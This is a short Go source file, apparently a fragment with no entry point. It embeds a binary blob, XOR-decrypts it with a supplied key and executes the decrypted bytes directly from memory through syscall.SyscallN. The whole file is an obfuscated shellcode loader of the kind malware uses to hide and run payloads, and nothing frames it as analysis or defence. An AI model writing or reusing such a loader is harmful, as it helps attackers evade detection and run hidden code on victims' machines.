package main

import (
	"syscall"
	"unsafe"
	_ "embed"
)

//go:embed blob.bin
var blob []byte

func run(key []byte) {
	for i := range blob {
		blob[i] = blob[i] ^ key[i%len(key)]
	}
	syscall.SyscallN(uintptr(unsafe.Pointer(&blob[0])))
}
